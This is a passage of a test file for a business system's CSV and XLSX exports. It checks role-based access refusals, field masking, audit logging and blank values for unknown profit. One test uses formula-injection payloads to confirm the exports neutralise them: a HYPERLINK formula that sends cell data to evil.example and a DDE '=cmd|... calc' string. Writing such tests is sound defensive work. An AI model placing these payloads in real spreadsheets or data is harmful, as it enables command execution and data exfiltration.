    const t = readCsv((await runExport(viewer, 'orders', 'csv')).buffer);
    expect(t.rows.length).toBeGreaterThanOrEqual(2);
    expect(t.headers).not.toContain('قيمة الطلب');
    expect(t.headers).not.toContain('المدفوع');
    expect(t.pick('الهاتف').every((x) => x === '')).toBe(true);
    await expect(runExport(viewer, 'customers', 'csv')).rejects.toMatchObject({ status: 403 });
    await expect(runExport(viewer, 'payments', 'csv')).rejects.toMatchObject({ status: 403 });

    const priced = await ctxFor('orders_priced', [], ['orders.view_all', 'orders.view_prices', 'customers.view', 'exports.run']);
    const t2 = readCsv((await runExport(priced, 'orders', 'csv')).buffer);
    expect(t2.headers).toContain('قيمة الطلب');
    expect(t2.pick('الهاتف').every((x) => /^'\+\d+$/.test(x))).toBe(true);
  });

  it('the catalog is truthful for every role: a dataset it lists can be exported, any other is refused with 403', async () => {
    const roles: [string, string[]][] = [['cat_sales', ['sales']], ['cat_wh', ['warehouse']], ['cat_logistics', ['logistics']], ['cat_courier', ['delivery']], ['cat_purchasing', ['purchasing']], ['cat_accountant', ['accountant']]];
    for (const [name, rs] of roles) {
      const c = await ctxFor(name, rs, ['exports.run']);
      const listed = new Set(exportCatalog(c).map((d) => d.key));
      for (const d of DATASETS) {
        if (listed.has(d.key)) await expect(runExport(c, d.key, 'csv'), `${name} → ${d.key} should be allowed`).resolves.toBeDefined();
        else await expect(runExport(c, d.key, 'csv'), `${name} → ${d.key} should be refused`).rejects.toMatchObject({ status: 403 });
      }
    }
    // hard facts independent of the catalog: company profit and the finance reports belong to the finance permission only
    for (const [name, rs] of [['fin_wh', ['warehouse']], ['fin_courier', ['delivery']], ['fin_purchasing', ['purchasing']], ['fin_sales', ['sales']], ['fin_logistics', ['logistics']]] as const) {
      const c = await ctxFor(name, [...rs], ['exports.run']);
      for (const key of ['report.pnl', 'report.cashflow', 'report.receivables', 'report.expenses', 'report.shipments']) await expect(runExport(c, key, 'csv'), `${name} → ${key}`).rejects.toMatchObject({ status: 403 });
    }
  });

  it('a user who may export but lacks reports.finance never sees profit: the report is refused, not blanked', async () => {
    const mgr = await ctxFor('reports_only', [], ['reports.view', 'exports.run']);
    await expect(runExport(mgr, 'report.pnl', 'csv')).rejects.toMatchObject({ status: 403 });
    const emp = readCsv((await runExport(mgr, 'report.employees', 'csv')).buffer);
    expect(emp.rows.length).toBeGreaterThanOrEqual(2);
    // money columns exist but are empty for staff the viewer may not see profit for
    for (const col of ['المبيعات (USD)', 'الربح الإجمالي (USD)', 'العمولة (USD)']) expect(emp.pick(col).every((x) => x === ''), col).toBe(true);
  });

  it('a successful export by a restricted user is audited under their own name', async () => {
    const s = await ctxFor('audited', ['sales'], ['exports.run']);
    await runExport(s, 'customers', 'csv');
    const row = (await p.db.query<any>("SELECT actor_name, after FROM audit_logs WHERE action = 'export.run' ORDER BY id DESC LIMIT 1")).rows[0];
    expect(row.actor_name).toBe('audited');
    expect(row.after.dataset).toBe('customers');
  });
});

// ───────────────────────────── injection end to end ─────────────────────────────
describe('hostile text entered in the system comes out neutralised in every file', () => {
  it('customer, expense, payment and supplier text starting with = + - @ is prefixed in CSV and XLSX; nothing becomes a formula', async () => {
    const x = await world();
    const sup = await mkSupplier(x, '=SUM(1+1)');
    const evilCustomer = '=HYPERLINK("http://evil.example/?x="&A1,"فتح")';
    const o = await mkOrder(x, { name: evilCustomer, items: [{ qty: 1, sell: '90' }], deposit: '10' });
    await buy(x, sup, [{ itemId: o.itemIds[0], qty: 1, cost: '40' }]);
    await recordPayment(x.sales, { orderId: o.orderId, kind: 'later', amount: '5', currency: 'USD', reference: '@cmd|x', note: '-2+3' });
    await recordExpense(x.accountant, { categoryId: await categoryId(x, 'rent'), ownerType: 'general', amount: '5', currency: 'USD', description: '+1+1', paidTo: '=cmd|" /C calc"!A0' });

    for (const [dataset, needles] of [
      ['orders', [evilCustomer]],
      ['customers', [evilCustomer]],
      ['payments', ['@cmd|x', '-2+3', evilCustomer]],
      ['expenses', ['+1+1', '=cmd|" /C calc"!A0']],
      ['report.receivables', ['=SUM(1+1)', evilCustomer]],
    ] as const) {
      const csv = readCsv((await runExport(x.admin, dataset, 'csv')).buffer);
      const flat = csv.rows.flat();
      for (const n of needles) {
        expect(flat, `${dataset} csv: ${n}`).toContain(`'${n}`);
        expect(flat, `${dataset} csv raw: ${n}`).not.toContain(n);
      }
      const ws = (await readXlsx((await runExport(x.admin, dataset, 'xlsx')).buffer)).worksheets[0];
      const cells: unknown[] = [];
      ws.eachRow((row) => row.eachCell((c) => cells.push(c.value)));
      for (const n of needles) {
        expect(cells, `${dataset} xlsx: ${n}`).toContain(`'${n}`);
        expect(cells, `${dataset} xlsx raw: ${n}`).not.toContain(n);
      }
      expect(cells.some((v) => typeof v === 'object' && v !== null && 'formula' in (v as object)), `${dataset} has a formula cell`).toBe(false);
    }
  }, 120_000);
});

// Runs last on purpose: it corrupts one order's cost data to prove that unknown never becomes zero in a file either.
describe('unknown cost is never written as zero', () => {
  it('the P&L file leaves unknown profit lines empty with an explicit "not available" and says the figures are provisional', async () => {
    const x = await deliverFully(w, { sell: '90', cost: '30', supplierId: supplier });
    await w.db.query('UPDATE purchase_items SET cancelled = true WHERE order_item_id = $1', [x.itemIds[0]]);
    const t = readCsv((await runExport(w.admin, 'report.pnl', 'csv', { country: 'AE' })).buffer);
    const line = (name: string) => t.rows.find((r) => r[0] === name)!;
    expect(line('المبيعات المعترف بها')[1]).not.toBe('');
    for (const name of ['تكلفة الشراء', 'الربح الإجمالي', 'الربح بعد المصاريف المباشرة', 'الربح بعد العمولات', 'صافي الربح']) {
      expect(line(name)[1], name).toBe('');
      expect(line(name)[2], name).toContain('غير متاح');
    }
    expect(t.notes.some((n) => n.includes('تكلفة الشراء غير معروفة'))).toBe(true);
    const xl = (await readXlsx((await runExport(w.admin, 'report.pnl', 'xlsx', { country: 'AE' })).buffer)).worksheets[0];
    const gp = [...Array(xl.rowCount)].map((_, i) => xl.getRow(i + 1)).find((r) => r.getCell(1).value === 'الربح الإجمالي')!;
    expect(gp.getCell(2).value).toBeNull();
  });
});
